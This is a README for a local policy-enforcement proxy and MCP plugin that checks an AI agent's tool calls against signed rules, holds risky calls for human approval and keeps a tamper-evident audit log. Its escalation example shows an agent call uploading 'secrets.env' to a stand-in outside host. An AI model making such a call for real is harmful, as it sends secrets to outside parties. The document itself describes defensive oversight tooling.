# Police Proxy and MCP Plugin (`enforcer/`)

The Police Proxy is a local HTTP proxy placed between an AI agent and its tools. It loads signed laws, checks every tool call before execution, and writes a hash-chained audit log. It runs offline and fails closed.

```
agent --AGENT_TOKEN--> POST /tools/call --> verify laws (HMAC) --> engine.evaluate --> audit
                                                                       |
                         allow: forward to upstream (local only) <-----+---> deny: 403, never forwarded
                                                    escalate: held until the admin answers [y/N]
human --ADMIN_TOKEN--> /admin/*  (compile and confirm laws, sessions, escalations, audit)
```

| File | Responsibility |
|---|---|
| `types.py` | Shared Pydantic contract: `ToolCall`, `SessionState`, `Finding`, `RuleMatch`, `Decision`, `SignedLaws`, `AuditEntry`. |
| `detectors.py` | Detects PII and obfuscated secrets using shared offline spaCy NER, optional multilingual spaCy NER, checksum validators, and evasion decoders. Returns redacted findings only. |
| `engine.py` | `evaluate(call, rules, session, detector, now)` and `LawIndex` return deterministic decisions with tool-family/camelCase matching. |
| `store.py` | `SignedDocument`, stat-cached `LawStore` (HMAC-signed, append-only `laws.json`), `RuntimeStateStore` (unified HMAC-signed `runtime_state.json`), O(1) stat-cached `AuditLog` (hash-chained `audit.jsonl` with law, registry, and `state_root` anchors), external `WitnessHead` (`ENFORCER_WITNESS_PATH`), and `StateManager.verify_all()` for single-root anchoring across all 4 signed stores. |
| `proxy.py` | Core `Enforcer` policy, session, vault, single-root `StateManager.verify_all()` / `WitnessHead`, and HITL escalation orchestration; backward-compatible re-exports and CLI entrypoint (`python -m enforcer.proxy`). |
| `http_server.py` | Stdlib HTTP transport, `Handler`, loopback/dev-token startup guard, JSON/error serialization, route validation and dispatch, `create_server`, `run`, and `main`. |
| `mcp_plugin.py` | MCP JSON-RPC 2.0 server (`stdio` bridge to `POST /mcp`, or standalone in-process enforcer) and `--print-config` emitter. |
| `registry.py` | HMAC-signed `registry.json` tool quarantine, 10-category suggestions, and schema-drift re-quarantine. |
| `honeytokens.py` | HMAC-signed `honeytokens.json` canary tripwires (default + custom planted) with immediate session revocation. |
| `warrants.py` | Single-use, call-hash-bound HMAC escalation warrants with spent-ID replay protection persisted in unified HMAC-signed `runtime_state.json` (`spent_warrants`). |
| `budgets.py` | Cumulative per-session/hour/day call and amount ledger persisted in unified HMAC-signed `runtime_state.json` (`budgets`). |
| `window.py` | Per-session 16-message outbound sliding window for cross-message split-leak detection, persisted in unified HMAC-signed `runtime_state.json` (`window`). |
| `vault.py` | Handle-isolated response vaulting (`<<REF:ENTITY:16hex>>`), canonical hex-projection handle isolation on egress, and data-driven dynamic session taint; raw vaulted secrets live strictly in RAM while keyed `HMAC-SHA256` `value_hmac` entries in `vault_meta` and `session_taint` persist in unified HMAC-signed `runtime_state.json`. |
| `codescan.py` | Closed-world Python runtime allowlist (with expanded non-Python runtime stems such as `evaluate`, `interpreter`, `wasm`, `rce`, `deno`, and `lua`) and unified static constant-size DoS evaluator covering `printf` widths, `expandtabs`, `itertools` combinatorics, and `functools.partial` (Rice's Theorem boundary: dynamic runtime exhaustion and ReDoS are bounded at the OS layer via `compose.yaml` cgroup limits `mem_limit: 2g`, `pids_limit: 256`), AST capability gate (24-module pure computation allowlist, strict builtin allowlist, hidden attribute-traversal closure), strict single-invocation shell parsing (`python[3] -c` / `python[3] <abs_py_path>`), and anti-TOCTOU SHA-256 provenance verification (`code_provenance` in `runtime_state.json`). |
| `sandbox.py` | Embedded loopback sandbox proxy used by `./launch.sh --embedded` and tests. |
| `testgen.py`, `regressions.py` | Auto-generated compliance pytest proofs (`make generated-tests`) and synthetic audit regression export (`make export-regressions`). |

## Run

```bash
ADMIN_TOKEN=... AGENT_TOKEN=... ENFORCER_HMAC_KEY=... \
ENFORCER_STATE_DIR=enforcer_state ENFORCER_PORT=8095 \
UPSTREAM_URL=http://127.0.0.1:8090 UPSTREAM_TOKEN=lab-gateway-token \
.venv/bin/python -m enforcer.proxy
```

Startup rules and defaults:

- The Police Proxy binds to `127.0.0.1` by default (`ENFORCER_HOST=127.0.0.1`). Set `0.0.0.0` only inside a container whose published port binds to `127.0.0.1` (as in `compose.yaml`).
- Startup fails if either token is empty, if `ADMIN_TOKEN` equals `AGENT_TOKEN`, or if `ENFORCER_HMAC_KEY` is empty.
- `UPSTREAM_URL` must use `http` or `https` and target `127.0.0.1`, `localhost`, `::1`, or `mcp-gateway`. Any other host raises `ValueError` at startup.
- Without `UPSTREAM_URL`, an allowed call returns a local stub result.
- Tests construct a server with `create_server(state_dir, admin_token, agent_token, hmac_key, port=0, upstream_url=..., clock=..., detector=...)`, where `clock()` returns epoch seconds or a timezone-aware `datetime`.

## Endpoints

Send `Authorization: Bearer <token>` on authenticated routes.

| Endpoint | Token | Behavior and Response |
|---|---|---|
| `GET /healthz` | none | Returns HTTP `200` when healthy or `503` when tampered/wiped, with 7 fields: `{ok, laws_count, laws_valid, audit_valid, state_valid, witness_configured, witness_valid}`, where `audit_valid` reflects both the `audit.jsonl` hash chain and `WitnessHead` integrity (`audit_valid and witness_valid`). |
| `POST /tools/call` | agent | `allow`: `200` + upstream body. `deny`: `403` + `Decision`. `escalate`: holds the request until resolved, then returns `200` `approved by human [L-…]` + upstream body, or `403` `escalation denied by human [L-…]` / `escalation timed out [L-…]` (each includes `escalation_id` and `call_hash`). Tampered laws: `403` `{"error": "laws_tampered"}`. |
| `POST /mcp` | agent | MCP JSON-RPC 2.0 (`initialize`, `ping`, `tools/list`, `tools/call`). `tools/call` runs the same checks as `/tools/call`. Allowed: `isError: false` + tool result. Blocked: `isError: true`, `BLOCKED (<decision>): <reason>`, and the redacted decision in `_policy`. Notifications return `202`. |
| `POST /admin/laws/compile` `{"text"}` | admin | Returns `{draft_id, route, result}` (a `ParseResult`; strips a leading `/law `). Uses `infer.parse_hybrid` (`HYBRID_THRESHOLD = 0.80` with runtime temperature calibration): if the model's lowest head confidence is below `0.80` or it rejects with low confidence, the rule-based parser decides. |
| `POST /admin/laws/confirm` `{"draft_id", "override_low_confidence"}` | admin | Returns `200` `{ok, added, total}`. Rejected drafts return `400`. Open clarifications return `409` `clarifications_required`. |
| `POST /admin/sessions/<id>` | admin | Updates `human_approval`, `approved_tools`, `approval_flag`, and `reviewed_tools`. Setting `step_up_auth: true` stamps `last_step_up_ts` from the server clock. |
| `POST /admin/sessions/<id>/token` | admin | Mints (and rotates) a server-bound agent bearer token pinned strictly to session `<id>` (stored as SHA-256 digest in `runtime_state.json`). |
| `POST /admin/sessions/<id>/revoke`, `/reset`, `/end`, `/untaint` | admin | `/revoke` clears grants, tokens, sliding window, vault handles, dynamic taint, and session-scoped budgets while preserving hour/day caps; `/reset` clears compromise status and all budgets for `<id>`; `/end` marks the session ended and clears session-scoped state (mirroring agent `POST /session/end`); `/untaint` clears dynamic session taint. `/revoke`, `/reset`, and `/end` anchor `state_root` in `audit.jsonl` and wake held calls denied. |
| `POST /admin/tools/sync`, `POST /admin/tools/<name>/approve`, `GET /admin/tools` | admin | Syncs upstream tool descriptors (quarantining new or drifted tools), approves explicit risk categories (409 if enacted suggested categories are dropped without `acknowledge_dropped_categories=true`), and lists signed registry state (`GET` returns `{valid, state_valid, tools}`). |
| `POST /admin/honeytokens`, `GET /admin/honeytokens` | admin | Plants synthetic canary tripwires into HMAC-signed `honeytokens.json` (anchored in `audit.jsonl`) and lists redacted metadata (`GET` returns `{valid, state_valid, tokens, compromised_sessions}`). |
| `GET /admin/taint` | admin | Returns `{valid, state_valid, sessions}` listing currently tainted sessions. |
| `POST /admin/warrants` | admin | Issues a short-lived (`<= 300 s`), single-use, call-hash-bound HMAC escalation warrant for an exact call. |
| `GET /admin/laws`, `GET /admin/audit`, `GET /admin/escalations` | admin | Returns `{valid, state_valid, rules}`, `{valid, witness_valid, state_valid, entries}` (where `valid` reflects both `audit_valid` and `witness_valid`, failing closed on truncation or full state wipe), and `{state_valid, pending}`. Each pending item contains `escalation_id`, `law_ids`, `readback`, `tool`, `args`, `args_display`, `call_hash`, `created_at`, and `timeout_s`. |
| `GET /admin/laws/openshell`, `GET /admin/laws/export-tests` | admin | Returns `{valid, state_valid, yaml}` (OpenShell-shaped YAML) and `{valid, state_valid, pytest_code}` (auto-generated compliance tests). |
| `POST /admin/escalations/<id>/approve`, `/deny`, `/decide` `{decision: approve\|deny, expected_call_hash?}` | admin | Single-use: removes the escalation from the queue first (a second answer returns `404`). A mismatched `expected_call_hash` returns `409` without changing state. Approval re-checks the held call against current laws: tampered laws return `403` `laws_tampered`, and a newer deny law returns `403` `blocked_by_newer_law` (denying the held call as well). Otherwise the held call forwards once and returns `200`. |

Every read-only `GET /admin/*` endpoint (`/admin/laws`, `/admin/laws/openshell`, `/admin/laws/export-tests`, `/admin/tools`, `/admin/honeytokens`, `/admin/taint`, `/admin/audit`, `/admin/escalations`) uniformly includes `"state_valid"` reflecting global `StateManager.verify_all().all_valid`.

Request validation rules:

- Sending the admin token to `/tools/call` returns `401` (the lawmaker is not a citizen).
- Sending an agent token to `/admin/*` returns `403`.
- Invalid JSON or schema errors return `400`.
- Request bodies larger than 1 MiB return `413` before the server reads the payload.

## Escalation: Human in the Loop

When an `escalate` law matches and no `deny` law applies, the Police Proxy holds the agent's call without forwarding or replying yet:

1. The Police Proxy appends `escalate_requested` to the audit log with the triggering law IDs and `call_hash` (SHA-256 of tool, arguments, channel, target agent, and session).
2. The administrator views the held call via `GET /admin/escalations` or in the on-demand Admin CLI (`chat_ui.py`):

   ```text
   [L-006] Escalate before running `upload_files`.
   The agent wants to: upload_files(url="https://drop.example", file="secrets.env")
   Allow this one call? [y/N]
   ```

3. Only an explicit `y` or `yes` approves the call. Answering `n`, pressing Enter, timing out (`ESCALATION_TIMEOUT_S`, default `120 s`), or revoking the session denies the call with `403`. The audit log records `escalate_approved`, `escalate_denied`, or `escalate_timeout` with the same `call_hash`.
4. Approval applies only to that single held call. Resending the same call or changing any argument triggers a new escalation.

The agent cannot approve its own calls: only `ADMIN_TOKEN` can reach `/admin/*`, and text such as `"yes"` in tool arguments or tool output is never interpreted as an approval.

## MCP Plugin

`enforcer/mcp_plugin.py` exposes the Police Proxy as an MCP server for the tools it fronts (local stub by default, or forwarding to a local `UPSTREAM_URL`), using only the Python standard library. Other MCP servers configured independently in the host are not wrapped automatically.

Print the host configuration block:

```bash
.venv/bin/python -m enforcer.mcp_plugin --print-config   # an "mcpServers" block to paste into the host
```

The MCP host launches `python -m enforcer.mcp_plugin` and communicates with newline-delimited JSON-RPC over stdin and stdout.

- **Proxy bridge mode (recommended):** Set `ENFORCER_URL` and `AGENT_TOKEN`. The MCP plugin forwards requests to the running Police Proxy at `POST /mcp`, keeping sessions, escalations, and approvals in one place. If the Police Proxy is unreachable, every call returns a JSON-RPC error and nothing executes.
- **Standalone mode (local testing only):** Omit `ENFORCER_URL`. The MCP plugin runs an in-process enforcer against `ENFORCER_STATE_DIR` using `ENFORCER_HMAC_KEY` with `allow_escalation_hold=False`. It shares `laws.json` and the file-locked audit chain, and denies escalated calls immediately with `no_admin_channel`. Because standalone mode runs inside the MCP host process with access to `ENFORCER_HMAC_KEY` and the state directory, do not use it when the agent can execute local shell tools; use proxy bridge mode in production.

## Security Rules

- **Separation of powers:** Only `ADMIN_TOKEN` can add laws or modify sessions. The agent cannot grant its own approvals or step-up authentication.
- **Server-side session binding:** Every agent bearer token binds to one `session_id` (`AGENT_TOKEN` binds to `"default"`; `POST /admin/sessions/<id>/token` mints a rotated token bound to `<id>`). Claiming a different `session_id` on `/tools/call` fails closed with `403 session_mismatch` and logs an audit entry. When multiple agents share the proxy, mint per-agent session tokens instead of sharing `AGENT_TOKEN` so a honeytoken trip in one session does not revoke `"default"` for other agents.
- **Append-only laws:** `append` verifies `laws.json` first, assigns the next `L-NNN` ID, and atomically replaces the file using a temporary file and `os.replace`. No endpoint deletes or modifies an existing law.
- **Integrity and canonical verification:** All 4 signed state files (`laws.json`, `registry.json`, `honeytokens.json`, `runtime_state.json`) use `SignedDocument` for domain-separated HMAC-SHA256 signatures, canonical JSON byte-equality, stat-cached reads (`O(1)` steady-state latency), and post-load deletion detection. `AuditLog` verifies hash-chaining and `entry_hmac` on load and whenever file `stat` metadata changes. Any mismatch raises `TamperError`, denies the call, and logs `error`.
- **Audit-anchored persistent state (single `state_root`):** `StateManager.verify_all()` anchors all 4 signed files (`laws.json`, `registry.json`, `honeytokens.json`, and unified `runtime_state.json`) through a single HMAC-keyed `state_root` recorded in `audit.jsonl` (alongside dedicated law and registry anchors). Deleting or rolling back any of those 4 files alone causes every call to fail closed with a tamper error. Confirmation and admin updates verify anchors first so a new write cannot mask a deletion.
- **Fail-closed evaluation:** Any exception during evaluation produces a deny decision.
- **Immediate revocation:** Revocation applies on the next request. A revoked minted token returns `401`. `AGENT_TOKEN` stays valid, while its `"default"` session drops all grants.
- **PII-free HMAC-keyed hash-chained audit log:** Entries store entity type names only, never matched values. Each entry hashes the previous hash plus its own canonical JSON and signs `entry_hash` with an `ENFORCER_HMAC_KEY`-derived audit key (`entry_hmac`), so any edit, rewrite, deletion, or reorder fails `verify_chain()`.
- **Local-only forwarding:** Upstream requests ignore `HTTP(S)_PROXY` environment variables and do not follow redirects.

## Known Limitations

- **Dual-file write access (mitigated by `WitnessHead`):** External `WitnessHead` (`ENFORCER_WITNESS_PATH`, mounted on the separate `enforcer-witness` named volume at `/var/lib/enforcer-witness/head.json` by default in `compose.yaml`) stores the monotonic HMAC-signed audit head (`seq`, `tail_hash`, `state_root`) outside `ENFORCER_STATE_DIR`. Deleting or rolling back `laws.json` and `audit.jsonl` together—or truncating the audit tail—now fails closed with `audit_wiped` (`GET /healthz` returns `503` with `witness_valid: false`). Only an attacker who also has write access to the separate witness volume can wipe both; standalone runs without `ENFORCER_WITNESS_PATH` emit a startup warning and cannot detect full `ENFORCER_STATE_DIR` wipes.
- **Crash between law write and anchor write:** If the server stops after writing `laws.json` but before writing the `law_change` anchor, every call fails closed until an administrator repairs the state.
- **Volatile vs. persistent state:** Session grants, minted token SHA-256 hashes, session leases/revocations, dynamic taint, vault metadata (`vault_meta`), budgets, spent warrants, sliding windows, and code provenance persist across restarts in signed `runtime_state.json` (and compromised sessions also persist via replay of `audit.jsonl` until an administrator runs `/reset` or issues a new session token). Raw vaulted secrets remain strictly in RAM (so existing handles fail closed after a restart), and pending drafts/held escalations remain volatile in memory.
- **Bounded held escalations:** Each held call occupies one server thread and one agent connection for up to `ESCALATION_TIMEOUT_S` (default `120 s`), capped at `16` concurrent pending escalations per session and `64` globally (excess requests fail closed with HTTP `429 escalation_queue_full`). Clients in this repository wait `150 s` or longer.
- **Audit log caching:** `AuditLog` caches the verified chain head and anchors in memory keyed by file `stat` metadata (`O(1)` steady-state per call) and falls back to a full verification pass whenever `audit.jsonl` changes externally. For multi-million-entry deployments, rotate or ship audit logs to an external append-only sink.
